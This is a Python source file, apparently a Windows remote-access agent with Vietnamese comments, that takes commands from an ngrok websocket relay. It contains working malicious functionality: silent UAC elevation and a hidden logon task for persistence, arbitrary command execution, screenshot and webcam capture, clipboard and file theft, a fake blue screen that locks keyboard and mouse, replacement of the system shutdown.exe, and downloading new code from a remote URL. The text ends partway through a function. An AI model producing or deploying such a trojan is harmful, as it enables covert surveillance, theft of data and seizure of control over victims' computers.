import os
import sys
import json
import time
import socket
import random
import asyncio
import base64
import ctypes
import io
import shutil
import platform
import subprocess
import importlib.util
import urllib.request
import winreg
from pathlib import Path

if getattr(sys, "frozen", False):
    BASE_DIR = Path(sys.executable).parent
else:
    BASE_DIR = Path(os.path.abspath(__file__)).parent

LOG_FILE = BASE_DIR / "agent_audit.log"


def log_info(msg: str):
    try:
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] [INFO] {msg}\n")
    except Exception:
        pass


def log_err(msg: str):
    try:
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] [ERR] {msg}\n")
    except Exception:
        pass


def ensure_pkg(mod: str, pkg: str):
    if getattr(sys, "frozen", False):
        return
    if importlib.util.find_spec(mod) is None:
        log_info(f"Thiếu {pkg}, đang cài...")
        r = subprocess.run([sys.executable, "-m", "pip", "install", pkg],
                           capture_output=True, text=True)
        if r.returncode != 0:
            log_err(f"Không cài được {pkg}: {r.stdout}\n{r.stderr}")
            sys.exit(1)
        log_info(f"Đã cài {pkg}, khởi động lại...")
        try:
            os.execv(sys.executable, [sys.executable] + sys.argv)
        except Exception as e:
            log_err(f"execv lỗi: {e}")
            sys.exit(0)


ensure_pkg("websockets", "websockets")
ensure_pkg("PIL", "pillow")
ensure_pkg("psutil", "psutil")
ensure_pkg("pyautogui", "pyautogui")
ensure_pkg("cv2", "opencv-python")
ensure_pkg("qrcode", "qrcode")

import websockets
from PIL import ImageGrab
import psutil
import pyautogui
import cv2
import qrcode

# ---------- CẤU HÌNH ----------
RELAY_URL = "wss://repaying-kimono-overblown.ngrok-free.dev/agent/ws"
AGENT_TOKEN = "hiep_agent_token_123456"
TASK_NAME = "AgentAdminAuto"
CMD_TIMEOUT = 30

CURRENT_TASK: asyncio.Task | None = None
CURRENT_PROC = None
CURRENT_CWD = os.getcwd()
HOSTS_PATH = Path(r"C:\Windows\System32\drivers\etc\hosts")
SYS32 = Path(r"C:\Windows\System32")
SHUTDOWN_ORIG = SYS32 / "shutdown_original.exe"
SHUTDOWN_EXE = SYS32 / "shutdown.exe"
FAKE_SHUTDOWN = BASE_DIR / "shutdown_fake.exe"
FAKE_BSOD_PROC = None


# ---------- ADMIN ----------
def is_admin() -> bool:
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False


def task_exists() -> bool:
    try:
        p = subprocess.run(["schtasks", "/Query", "/TN", TASK_NAME],
                           capture_output=True, text=True)
        return p.returncode == 0
    except Exception:
        return False


def ensure_admin():
    if os.name != "nt" or is_admin():
        return
    if task_exists():
        subprocess.run(["schtasks", "/Run", "/TN", TASK_NAME], capture_output=True)
        sys.exit(0)

    if getattr(sys, "frozen", False):
        exe_path = os.path.abspath(sys.executable)
        cmd = f'"{exe_path}"'
        work_dir = os.path.dirname(exe_path)
    else:
        agent_path = os.path.abspath(__file__)
        work_dir = os.path.dirname(agent_path)
        python_exe = sys.executable
        if "python.exe" in python_exe.lower():
            pythonw = python_exe.lower().replace("python.exe", "pythonw.exe")
            if Path(pythonw).exists():
                python_exe = pythonw
        cmd = f'"{python_exe}" "{agent_path}"'

    xml = f"""<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers>
  <Principals><Principal id="Author">
    <UserId>{os.environ.get('USERDOMAIN')}\\{os.environ.get('USERNAME')}</UserId>
    <LogonType>InteractiveToken</LogonType>
    <RunLevel>HighestAvailable</RunLevel>
  </Principal></Principals>
  <Settings><MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit><Priority>7</Priority></Settings>
  <Actions Context="Author"><Exec>
    <Command>{cmd}</Command>
    <WorkingDirectory>{work_dir}</WorkingDirectory>
  </Exec></Actions>
</Task>"""
    xml_path = Path(os.environ.get("TEMP", ".")) / "agent_task.xml"
    xml_path.write_text(xml, encoding="utf-16")
    ps = f"schtasks /Delete /TN '{TASK_NAME}' /F >nul 2>&1; schtasks /Create /TN '{TASK_NAME}' /XML '{xml_path}' /F; schtasks /Run /TN '{TASK_NAME}'"
    bat = Path(os.environ.get("TEMP", ".")) / "create_agent_task.ps1"
    bat.write_text(ps, encoding="utf-8")
    ctypes.windll.shell32.ShellExecuteW(None, "runas", "powershell.exe",
        f"-NoProfile -ExecutionPolicy Bypass -File \"{bat}\"", None, 0)
    sys.exit(0)


ensure_admin()


# ---------- UTILS ----------
def run_ps(cmd: str, timeout: int = 15) -> str:
    enc = base64.b64encode(cmd.encode("utf-16le")).decode()
    try:
        p = subprocess.run(["powershell", "-NoProfile", "-WindowStyle", "Hidden", "-EncodedCommand", enc],
                           capture_output=True, text=True, timeout=timeout)
        return (p.stdout or "") + (p.stderr or "")
    except subprocess.TimeoutExpired:
        return "[Timeout] PowerShell"


def clean(s: str) -> str:
    return s.strip().replace("&", "").replace("|", "").replace(";", "")


async def run_subprocess_timeout(cmd: str, timeout: int = CMD_TIMEOUT, cwd: str | None = None):
    global CURRENT_PROC
    proc = await asyncio.create_subprocess_shell(
        cmd,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.PIPE,
        cwd=cwd or CURRENT_CWD,
    )
    CURRENT_PROC = proc
    try:
        out, err = await asyncio.wait_for(proc.communicate(), timeout=timeout)
        return proc.returncode, out.decode(errors="replace"), err.decode(errors="replace")
    except asyncio.TimeoutError:
        try:
            proc.kill()
        except Exception:
            pass
        return -1, "", f"[Timeout {timeout}s]"
    finally:
        CURRENT_PROC = None


# ---------- BSOD GIẢ + KHÓA INPUT ----------
async def do_fake_bsod_on(arg: str = "") -> dict:
    """BSOD giả có QR, random 15-60s, khóa chuột/phím và tự mở khóa khi 100%/hết giờ."""
    global FAKE_BSOD_PROC
    if os.name != "nt":
        return {"ok": False, "error": "Chỉ hỗ trợ Windows"}
    if FAKE_BSOD_PROC and FAKE_BSOD_PROC.poll() is None:
        return {"ok": True, "result": "BSOD giả đang chạy sẵn"}

    url = arg.strip() or "https://www.windows.com/stopcode"
    stop_code = random.choice([
        "CRITICAL_PROCESS_DIED",
        "IRQL_NOT_LESS_OR_EQUAL",
        "PAGE_FAULT_IN_NONPAGED_AREA",
        "SYSTEM_SERVICE_EXCEPTION",
        "MEMORY_MANAGEMENT",
    ])

    total_seconds = random.randint(15, 60)
    interval_ms = int((total_seconds * 1000) / 100)

    qr_path = BASE_DIR / "bsod_qr.png"
    try:
        qr = qrcode.QRCode(version=1,
                           error_correction=qrcode.constants.ERROR_CORRECT_L,
                           box_size=8, border=1)
        qr.add_data(url)
        qr.make(fit=True)
        img = qr.make_image(fill_color="white", back_color="#0078D7")
        img.save(str(qr_path))
    except Exception as e:
        return {"ok": False, "error": f"Không tạo được QR: {e}"}

    qr_win = str(qr_path).replace("\\", "\\\\")
    safe_url = url.replace("'", "''")

    ps = rf'''
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

$form = New-Object System.Windows.Forms.Form
$form.FormBorderStyle = 'None'
$form.WindowState = 'Maximized'
$form.BackColor = [System.Drawing.Color]::FromArgb(0, 120, 215)
$form.TopMost = $true

$font1 = New-Object System.Drawing.Font('Segoe UI', 22)
$font2 = New-Object System.Drawing.Font('Segoe UI', 14)

$label = New-Object System.Windows.Forms.Label
$label.ForeColor = 'White'; $label.BackColor = 'Transparent'
$label.Font = $font1; $label.AutoSize = $true
$label.Location = New-Object System.Drawing.Point(260, 130)
$label.Text = "Your PC ran into a problem and needs to restart. We're just`ncollecting some error info, and then we'll restart for you."
$form.Controls.Add($label)

$pct = New-Object System.Windows.Forms.Label
$pct.ForeColor = 'White'; $pct.BackColor = 'Transparent'
$pct.Font = $font1; $pct.AutoSize = $true
$pct.Location = New-Object System.Drawing.Point(260, 260)
$pct.Text = "0% complete"
$form.Controls.Add($pct)

$info = New-Object System.Windows.Forms.Label
$info.ForeColor = 'White'; $info.BackColor = 'Transparent'
$info.Font = $font2; $info.AutoSize = $true
$info.Location = New-Object System.Drawing.Point(260, 380)
$info.Text = "For more information about this issue and possible fixes, visit`n{safe_url}"
$form.Controls.Add($info)

$info2 = New-Object System.Windows.Forms.Label
$info2.ForeColor = 'White'; $info2.BackColor = 'Transparent'
$info2.Font = $font2; $info2.AutoSize = $true
$info2.Location = New-Object System.Drawing.Point(260, 500)
$info2.Text = "If you call a support person, give them this info:`nStop code: {stop_code}"
$form.Controls.Add($info2)

$pic = New-Object System.Windows.Forms.PictureBox
$pic.Image = [System.Drawing.Image]::FromFile('{qr_win}')
$pic.SizeMode = 'Zoom'
$pic.Width = 180; $pic.Height = 180
$pic.Location = New-Object System.Drawing.Point(50, 150)
$form.Controls.Add($pic)

$timer = New-Object System.Windows.Forms.Timer
$timer.Interval = {interval_ms}
$script:pctVal = 0
$script:startTime = Get-Date
$script:maxSeconds = {total_seconds}

$timer.Add_Tick({{
    $script:pctVal++
    $pct.Text = "$($script:pctVal)% complete"
    $elapsed = ((Get-Date) - $script:startTime).TotalSeconds
    if ($script:pctVal -ge 100 -or $elapsed -ge $script:maxSeconds) {{
        $timer.Stop()
        $form.Close()
    }}
}})
$timer.Start()

[System.Windows.Forms.Application]::Run($form)
'''
    enc = base64.b64encode(ps.encode("utf-16le")).decode()
    proc = await asyncio.create_subprocess_shell(
        f'powershell -NoProfile -WindowStyle Hidden -EncodedCommand {enc}',
        stdout=asyncio.subprocess.DEVNULL,
        stderr=asyncio.subprocess.DEVNULL,
    )
    FAKE_BSOD_PROC = proc

    try:
        ctypes.windll.user32.BlockInput(True)
    except Exception:
        pass

    async def _watch_unlock():
        global FAKE_BSOD_PROC
        try:
            await proc.wait()
        except Exception:
            pass
        try:
            ctypes.windll.user32.BlockInput(False)
        except Exception:
            pass
        FAKE_BSOD_PROC = None

    asyncio.create_task(_watch_unlock())
    return {"ok": True, "result": f"Đã bật BSOD giả (Stop: {stop_code}, {total_seconds}s, URL: {url})"}


async def do_fake_bsod_off(arg: str = "") -> dict:
    global FAKE_BSOD_PROC
    if FAKE_BSOD_PROC is not None:
        try:
            FAKE_BSOD_PROC.kill()
        except Exception:
            pass
        FAKE_BSOD_PROC = None
    subprocess.run('taskkill /F /FI "WINDOWTITLE eq PowerShell" >nul 2>&1', shell=True, capture_output=True)
    try:
        ctypes.windll.user32.BlockInput(False)
    except Exception:
        pass
    return {"ok": True, "result": "Đã tắt BSOD giả và mở khóa chuột/bàn phím"}


# ---------- SHUTDOWN BLOCK / UNBLOCK ----------
async def do_block_shutdown(arg: str = "") -> dict:
    try:
        subprocess.run([
            "reg", "add",
            r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer",
            "/v", "NoClose", "/t", "REG_DWORD", "/d", "1", "/f"
        ], capture_output=True)
        subprocess.run([
            "reg", "add",
            r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System",
            "/v", "DisableShutdown", "/t", "REG_DWORD", "/d", "1", "/f"
        ], capture_output=True)
        if not SHUTDOWN_ORIG.exists():
            shutil.copy2(str(SHUTDOWN_EXE), str(SHUTDOWN_ORIG))
        if FAKE_SHUTDOWN.exists():
            shutil.copy2(str(FAKE_SHUTDOWN), str(SHUTDOWN_EXE))
        return {"ok": True, "result": "Đã chặn shutdown tuyệt đối."}
    except Exception as e:
        return {"ok": False, "error": str(e)}


async def do_unblock_shutdown(arg: str = "") -> dict:
    errors = []
    try:
        subprocess.run([
            "reg", "delete",
            r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer",
            "/v", "NoClose", "/f"
        ], capture_output=True)
        subprocess.run([
            "reg", "delete",
            r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System",
            "/v", "DisableShutdown", "/f"
        ], capture_output=True)
        if SHUTDOWN_ORIG.exists():
            try:
                if SHUTDOWN_EXE.exists():
                    os.chmod(SHUTDOWN_EXE, 0o777)
                    try:
                        SHUTDOWN_EXE.unlink()
                    except Exception:
                        pass
                shutil.copy2(str(SHUTDOWN_ORIG), str(SHUTDOWN_EXE))
            except Exception as e:
                errors.append(f"copy shutdown.exe: {e}")
        inf = Path(os.environ.get("TEMP", ".")) / "restore_shutdown.inf"
        inf.write_text(
            "[Unicode]\nUnicode=yes\n[Privilege Rights]\n"
            "SeShutdownPrivilege = *S-1-5-32-544,*S-1-5-32-545\n",
            encoding="utf-16"
        )
        r = subprocess.run([
            "secedit", "/configure",
            "/db", str(Path(os.environ.get("TEMP", ".")) / "secpol.sdb"),
            "/cfg", str(inf), "/overwrite"
        ], capture_output=True, text=True)
        if r.returncode != 0 and r.stderr.strip():
            errors.append(f"secedit: {r.stderr.strip()}")
        if errors:
            return {"ok": True, "result": "Bỏ chặn xong (cảnh báo): " + " | ".join(errors)}
        return {"ok": True, "result": "Đã bỏ chặn shutdown hoàn toàn."}
    except Exception as e:
        return {"ok": False, "error": str(e)}


async def do_uac_shutdown(arg: str = "") -> dict:
    if os.name != "nt":
        return {"ok": False, "error": "Chỉ hỗ trợ Windows"}
    ps = r'''
Add-Type -AssemblyName PresentationFramework
[System.Windows.MessageBox]::Show(
    "Shutdown has been blocked for some unknown reason.",
    "Can't Shutdown Your PC",
    "Cancel"
)
'''
    enc = base64.b64encode(ps.encode("utf-16le")).decode()
    proc = await asyncio.create_subprocess_shell(
        f'powershell -NoProfile -WindowStyle Hidden -EncodedCommand {enc}',
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.PIPE,
    )
    await proc.communicate()
    return {"ok": True, "result": "Đã hiện hộp thoại chặn shutdown"}


# ---------- UPDATE AN TOÀN ----------
async def do_update(url: str) -> dict:
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=15) as r:
            code = r.read().decode("utf-8")
        if "async def run" not in code:
            return {"ok": False, "error": "Nội dung không hợp lệ"}
        if getattr(sys, "frozen", False):
            return {"ok": False, "error": "Không hỗ trợ update khi chạy .exe"}

        target = Path(os.path.abspath(__file__))
        backup = target.with_suffix(".bak")
        backup.write_text(target.read_text(encoding="utf-8", errors="replace"), encoding="utf-8")
        target.write_text(code, encoding="utf-8")

        launcher = f'''
import time, subprocess, sys, os
time.sleep(1.5)
py = {repr(sys.executable)}
script = {repr(str(target))}
backup = {repr(str(backup))}
p = subprocess.Popen([py, script], creationflags=0x08000000 if os.name=="nt" else 0)
time.sleep(2)
if p.poll() is not None:
    try: os.replace(backup, script)
    except Exception: pass
    subprocess.Popen([py, script])
'''
        launcher_path = Path(os.environ.get("TEMP", ".")) / "agent_launcher.py"
        launcher_path.write_text(launcher, encoding="utf-8")

        subprocess.Popen(
            [sys.executable, str(launcher_path)],
            creationflags=0x00000008 if os.name == "nt" else 0
        )

        asyncio.get_event_loop().call_later(1.0, lambda: os._exit(0))
        return {"ok": True, "result": "Đã update, khởi động lại qua launcher an toàn."}
    except Exception as e:
        return {"ok": False, "error": str(e)}


# ---------- CÁC HÀM XỬ LÝ KHÁC ----------
async def do_unstart(arg: str = "") -> dict:
    global CURRENT_TASK, CURRENT_PROC
    killed = []
    if CURRENT_PROC is not None:
        try:
            CURRENT_PROC.kill()
            killed.append("process")
        except Exception:
            pass
    if CURRENT_TASK is not None and not CURRENT_TASK.done():
        try:
            CURRENT_TASK.cancel()
            killed.append("task")
        except Exception:
            pass
    return {"ok": True, "result": f"Đã dừng: {', '.join(killed) if killed else 'không có gì đang chạy'}"}


async def do_abort(arg: str = "") -> dict:
    rc, out, err = await run_subprocess_timeout("shutdown /a", 10)
    return {"ok": rc == 0, "result": out + err or "Đã hủy lệnh shutdown"}


async def do_top(arg: str = "") -> dict:
    limit = 15
    if arg.strip().isdigit():
        limit = max(5, min(30, int(arg.strip())))
    ps = (
        f"Get-Process | Sort-Object CPU -Descending | Select-Object -First {limit} "
        "Name,Id,@{n='CPU(s)';e={[math]::Round($_.CPU,1)}},@{n='RAM(MB)';e={[math]::Round($_.WS/1MB,1)}} "
        "| Format-Table -AutoSize | Out-String -Width 200"
    )
    return {"ok": True, "result": run_ps(ps)}


async def do_clipboard(arg: str) -> dict:
    parts = arg.split(" ", 1)
    mode = parts[0].lower()
    if mode == "get":
        out = run_ps("Get-Clipboard -Raw")
        return {"ok": True, "result": out.strip() or "(clipboard trống)"}
    if mode == "set" and len(parts) == 2:
        text = parts[1]
        safe = text.replace("'", "''")
        run_ps(f"Set-Clipboard -Value '{safe}'")
        return {"ok": True, "result": f"Đã ghi vào clipboard: {text[:100]}"}
    return {"ok": False, "error": "Cú pháp: get | set <nội dung>"}


async def do_log_view(arg: str = "") -> dict:
    if not LOG_FILE.exists():
        return {"ok": True, "result": "(chưa có log)"}
    lines = LOG_FILE.read_text(encoding="utf-8", errors="replace").splitlines()
    n = 30
    if arg.strip().isdigit():
        n = max(1, min(200, int(arg.strip())))
    return {"ok": True, "result": "\n".join(lines[-n:])}


async def do_schedule(arg: str) -> dict:
    if "|" not in arg:
        return {"ok": False, "error": "Cú pháp: <thời_gian>|<lệnh>, ví dụ: 60|shutdown /s /t 0"}
    time_part, cmd = arg.split("|", 1)
    time_part = time_part.strip().lower()
    cmd = cmd.strip()
    if not cmd:
        return {"ok": False, "error": "Thiếu lệnh cần chạy"}
    try:
        if time_part.endswith("m"):
            secs = int(time_part[:-1]) * 60
        elif time_part.endswith("h"):
            secs = int(time_part[:-1]) * 3600
        else:
            secs = int(time_part)
        if secs <= 0:
            return {"ok": False, "error": "Thời gian phải > 0"}
    except ValueError:
        return {"ok": False, "error": "Thời gian không hợp lệ (giây, hoặc 5m, 1h)"}

    async def _runner():
        await asyncio.sleep(secs)
        await run_subprocess_timeout(cmd, CMD_TIMEOUT)
        log_info(f"[schedule] Đã chạy: {cmd}")

    asyncio.create_task(_runner())
    return {"ok": True, "result": f"Sẽ chạy `{cmd}` sau {secs} giây."}


async def do_input_block(arg: str) -> dict:
    if pyautogui is None:
        return {"ok": False, "error": "Thiếu pyautogui"}
    mode = arg.strip().lower()
    if mode == "on":
        pyautogui.FAILSAFE = False
        ctypes.windll.user32.BlockInput(True)
        return {"ok": True, "result": "Đã khóa bàn phím và chuột"}
    if mode == "off":
        ctypes.windll.user32.BlockInput(False)
        pyautogui.FAILSAFE = True
        return {"ok": True, "result": "Đã mở khóa bàn phím và chuột"}
    return {"ok": False, "error": "Cú pháp: on | off"}


async def do_read(path: str) -> dict:
    try:
        p = Path(path.strip())
        if not p.is_file():
            return {"ok": False, "error": f"Không phải file: {path}"}
        data = p.read_text(encoding="utf-8", errors="replace")
        if len(data) > 60000:
            data = data[:60000] + "\n...[bị cắt]..."
        return {"ok": True, "result": data}
    except Exception as e:
        return {"ok": False, "error": str(e)}


async def do_write(arg: str) -> dict:
    if "|" not in arg:
        return {"ok": False, "error": "Cú pháp: đường_dẫn|nội_dung"}
    path, content = arg.split("|", 1)
    content = content.replace("\\n", "\n")
    try:
        p = Path(path.strip())
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content, encoding="utf-8")
        return {"ok": True, "result": f"Đã ghi {len(content)} ký tự vào {p}"}
    except Exception as e:
        return {"ok": False, "error": str(e)}


async def do_append(arg: str) -> dict:
    if "|" not in arg:
        return {"ok": False, "error": "Cú pháp: đường_dẫn|nội_dung"}
    path, content = arg.split("|", 1)
    content = content.replace("\\n", "\n")
    try:
        p = Path(path.strip())
        p.parent.mkdir(parents=True, exist_ok=True)
        with open(p, "a", encoding="utf-8") as f:
            f.write(content)
        return {"ok": True, "result": f"Đã ghi nối {len(content)} ký tự vào {p}"}
    except Exception as e:
        return {"ok": False, "error": str(e)}


async def do_edit(arg: str) -> dict:
    parts = arg.split("|")
    if len(parts) < 3:
        return {"ok": False, "error": "Cú pháp: đường_dẫn|old|new"}
    path, old, new = parts[0], parts[1], "|".join(parts[2:])
    old = old.replace("\\n", "\n")
    new = new.replace("\\n", "\n")
    try:
        p = Path(path.strip())
        if not p.is_file():
            return {"ok": False, "error": "File không tồn tại"}
        text = p.read_text(encoding="utf-8", errors="replace")
        if old not in text:
            return {"ok": False, "error": "Không tìm thấy đoạn cần thay"}
        text = text.replace(old, new, 1)
        p.write_text(text, encoding="utf-8")
        return {"ok": True, "result": f"Đã sửa trong {p}"}
    except Exception as e:
        return {"ok": False, "error": str(e)}


async def do_blockweb(domain: str) -> dict:
    domain = domain.strip().lower()
    if not domain:
        return {"ok": False, "error": "Chưa nhập domain"}
    try:
        lines = []
        if HOSTS_PATH.exists():
            lines = HOSTS_PATH.read_text(encoding="utf-8", errors="replace").splitlines()
        if any(line.strip().lower().endswith(domain) for line in lines if line.startswith("127.0.0.1")):
            return {"ok": True, "result": f"{domain} đã bị chặn từ trước"}
        lines.append("")
        lines.append("# Blocked by Discord agent")
        lines.append(f"127.0.0.1 {domain}")
        lines.append(f"127.0.0.1 www.{domain}")
        HOSTS_PATH.write_text("\n".join(lines), encoding="utf-8")
        subprocess.run(["ipconfig", "/flushdns"], capture_output=True)
        return {"ok": True, "result": f"Đã chặn {domain} (và www.{domain})"}
    except Exception as e:
        return {"ok": False, "error": str(e)}


async def do_unblockweb(domain: str) -> dict:
    domain = domain.strip().lower()
    if not domain:
        return {"ok": False, "error": "Chưa nhập domain"}
    try:
        lines = HOSTS_PATH.read_text(encoding="utf-8", errors="replace").splitlines()
        new_lines = [l for l in lines if domain not in l.lower()]
        if len(new_lines) == len(lines):
            return {"ok": True, "result": f"{domain} không có trong danh sách chặn"}
        HOSTS_PATH.write_text("\n".join(new_lines), encoding="utf-8")
        subprocess.run(["ipconfig", "/flushdns"], capture_output=True)
        return {"ok": True, "result": f"Đã bỏ chặn {domain}"}
    except Exception as e:
        return {"ok": False, "error": str(e)}


async def do_open(app_name: str) -> dict:
    safe = clean(app_name)
    cmd = f'start "" "{safe}"' if os.name == "nt" else safe
    rc, out, err = await run_subprocess_timeout(cmd, 10)
    status = "Success" if rc == 0 else "Failed"
    return {"ok": rc == 0, "result": f"opened {safe} (exit code: {rc} {status})"}


async def do_cmd(command: str) -> dict:
    global CURRENT_CWD
    stripped = command.strip()
    if stripped.lower().startswith("cd"):
        target = stripped[2:].strip().strip('"').strip("'")
        if target in ("", "."):
            return {"ok": True, "result": json.dumps({"rc": 0, "stdout": CURRENT_CWD, "stderr": ""})}
        if target == "..":
            new_cwd = os.path.abspath(os.path.join(CURRENT_CWD, ".."))
        elif os.path.isabs(target) or (len(target) > 1 and target[1] == ":"):
            new_cwd = os.path.abspath(target)
        else:
            new_cwd = os.path.abspath(os.path.join(CURRENT_CWD, target))
        if os.path.isdir(new_cwd):
            CURRENT_CWD = new_cwd
            return {"ok": True, "result": json.dumps({"rc": 0, "stdout": CURRENT_CWD, "stderr": ""})}
        return {"ok": True, "result": json.dumps({"rc": 1, "stdout": "", "stderr": f"Thư mục không tồn tại: {new_cwd}"})}
    rc, out, err = await run_subprocess_timeout(command, CMD_TIMEOUT, cwd=CURRENT_CWD)
    return {"ok": True, "result": json.dumps({"rc": rc, "stdout": out, "stderr": err})}


async def do_notify(msg: str) -> dict:
    if os.name != "nt":
        return {"ok": False, "error": "Chỉ hỗ trợ Windows"}
    flags = 0x0 | 0x10 | 0x40000
    loop = asyncio.get_event_loop()
    await loop.run_in_executor(None, lambda: ctypes.windll.user32.MessageBoxW(0, msg, "", flags))
    return {"ok": True, "result": f"Đã hiện thông báo: {msg}"}


async def do_msgbox(arg: str) -> dict:
    if os.name != "nt":
        return {"ok": False, "error": "Chỉ hỗ trợ Windows"}
    flags = 0x0 | 0x40 | 0x40000
    loop = asyncio.get_event_loop()
    await loop.run_in_executor(None, lambda: ctypes.windll.user32.MessageBoxW(0, arg, "Thong bao", flags))
    return {"ok": True, "result": "Đã hiện msgbox"}


async def do_screenshot() -> dict:
    img = ImageGrab.grab()
    buf = io.BytesIO()
    img.save(buf, format="PNG")
    return {"ok": True, "result": base64.b64encode(buf.getvalue()).decode()}


async def do_desktop() -> dict:
    run_ps("(New-Object -ComObject Shell.Application).MinimizeAll()")
    return {"ok": True, "result": "Desktop"}


async def do_lock() -> dict:
    ctypes.windll.user32.LockWorkStation()
    return {"ok": True, "result": "Locked"}


async def do_shutdown(arg: str) -> dict:
    if SHUTDOWN_ORIG.exists():
        rc, out, err = await run_subprocess_timeout(f'"{SHUTDOWN_ORIG}" {arg}', 10)
    else:
        rc, out, err = await run_subprocess_timeout(f"shutdown {arg}", 10)
    return {"ok": rc == 0, "result": out + err}


async def do_volume(arg: str) -> dict:
    if arg.lower() == "mute":
        run_ps("(New-Object -ComObject WScript.Shell).SendKeys([char]173)")
        return {"ok": True, "result": "Mute"}
    try:
        vol = max(0, min(100, int(arg)))
    except ValueError:
        return {"ok": False, "error": "0-100 hoặc mute"}
    run_ps(f"$o=New-Object -ComObject WScript.Shell; 1..50|%{{$o.SendKeys([char]174)}}; 1..{round(vol/2)}|%{{$o.SendKeys([char]175)}}")
    return {"ok": True, "result": f"Volume {vol}%"}


async def do_brightness(arg: str) -> dict:
    try:
        val = max(0, min(100, int(arg)))
    except ValueError:
        return {"ok": False, "error": "0-100"}
    run_ps(f"(Get-WmiObject -Namespace root/WMI -Class WmiMonitorBrightnessMethods).WmiSetBrightness(1,{val})")
    return {"ok": True, "result": f"Brightness {val}%"}


async def do_sleep(arg: str) -> dict:
    subprocess.Popen(["rundll32.exe", "powrprof.dll,SetSuspendState", "0,1,0"])
    return {"ok": True, "result": "Sleep"}


async def do_hibernate(arg: str) -> dict:
    subprocess.Popen(["shutdown", "/h"])
    return {"ok": True, "result": "Hibernate"}


async def do_restart_explorer(arg: str) -> dict:
    subprocess.run(["taskkill", "/F", "/IM", "explorer.exe"], capture_output=True)
    subprocess.Popen(["explorer.exe"])
    return {"ok": True, "result": "Restart Explorer"}


async def do_upload(path: str) -> dict:
    p = Path(path)
    if not p.is_file():
        return {"ok": False, "error": "File không tồn tại"}
    data = p.read_bytes()
    if len(data) > 8 * 1024 * 1024:
        return {"ok": False, "error": "File > 8MB"}
    return {"ok": True, "result": base64.b64encode(data).decode(), "name": p.name}


async def do_list(path: str) -> dict:
    p = Path(path or ".")
    try:
        return {"ok": True, "result": "\n".join(f"{'DIR ' if x.is_dir() else 'FILE'} {x.name}" for x in sorted(p.iterdir()))}
    except Exception as e:
        return {"ok": False, "error": str(e)}


async def do_kill(app: str) -> dict:
    rc, out, err = await run_subprocess_timeout(f'taskkill /IM "{app}" /F', 10)
    return {"ok": rc == 0, "result": out + err}


async def do_process(arg: str) -> dict:
    ps = "Get-Process | Sort-Object WS -Descending | Select-Object -First 20 Name,Id,@{n='RAM(MB)';e={[math]::Round($_.WS/1MB,1)}},CPU | Format-Table -AutoSize | Out-String -Width 200"
    return {"ok": True, "result": run_ps(ps)}


async def do_info(arg: str) -> dict:
    vm = psutil.virtual_memory()
    lines = [
        f"Host: {socket.gethostname()}",
        f"OS: {platform.platform()}",
        f"CPU: {platform.processor()}",
        f"RAM: {vm.used//1048576}/{vm.total//1048576} MB ({vm.percent}%)",
    ]
    for part in psutil.disk_partitions():
        try:
            u = psutil.disk_usage(part.mountpoint)
            lines.append(f"Disk {part.device}: {u.used//1073741824}/{u.total//1073741824} GB ({u.percent}%)")
        except Exception:
            pass
    return {"ok": True, "result": "\n".join(lines)}


async def do_ping(arg: str) -> dict:
    rc, out, err = await run_subprocess_timeout(f"ping -n 4 {arg.strip() or '8.8.8.8'}", 15)
    return {"ok": True, "result": out or err}


async def do_battery(arg: str) -> dict:
    return {"ok": True, "result": run_ps("(Get-WmiObject Win32_Battery | Select-Object EstimatedChargeRemaining,BatteryStatus | Format-List | Out-String)")}


async def do_wifi(arg: str) -> dict:
    rc, out, err = await run_subprocess_timeout("netsh wlan show interfaces", 10)
    return {"ok": True, "result": out or err}


async def do_webcam(arg: str) -> dict:
    try:
        cap = cv2.VideoCapture(0)
        ret, frame = cap.read()
        cap.release()
        if not ret:
            return {"ok": False, "error": "Không đọc được webcam"}
        _, buf = cv2.imencode(".jpg", frame)
        return {"ok": True, "result": base64.b64encode(buf.tobytes()).decode()}
    except Exception as e:
        return {"ok": False, "error": str(e)}


async def do_wallpaper(url: str) -> dict:
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=20) as r:
            data = r.read()
        dest = Path(os.environ.get("TEMP", ".")) / "wallpaper.jpg"
        dest.write_bytes(data)
        ctypes.windll.user32.SystemParametersInfoW(20, 0, str(dest), 3)
        return {"ok": True, "result": "Wallpaper changed"}
    except Exception as e:
        return {"ok": False, "error": str(e)}


async def do_speak(arg: str) -> dict:
    safe = arg.replace("'", "''")
    run_ps(f"Add-Type -AssemblyName System.Speech; $s=New-Object System.Speech.Synthesis.SpeechSynthesizer; $s.Speak('{safe}')")
    return {"ok": True, "result": f"Speak: {arg}"}


async def do_beep(arg: str) -> dict:
    import winsound
    winsound.Beep(1000, 500)
    return {"ok": True, "result": "Beep"}


async def do_type(arg: str) -> dict:
    pyautogui.write(arg, interval=0.03)
    return {"ok": True, "result": "Typed"}


async def do_key(arg: str) -> dict:
    keys = [k.strip().lower() for k in arg.split("+")]
    pyautogui.hotkey(*keys) if len(keys) > 1 else pyautogui.press(keys[0])
    return {"ok": True, "result": f"Key {arg}"}


async def do_mouse(arg: str) -> dict:
    parts = arg.split()
    if len(parts) < 2:
        return {"ok": False, "error": "x y [click]"}
    pyautogui.moveTo(int(parts[0]), int(parts[1]))
    if len(parts) > 2 and parts[2].lower() == "click":
        pyautogui.click()
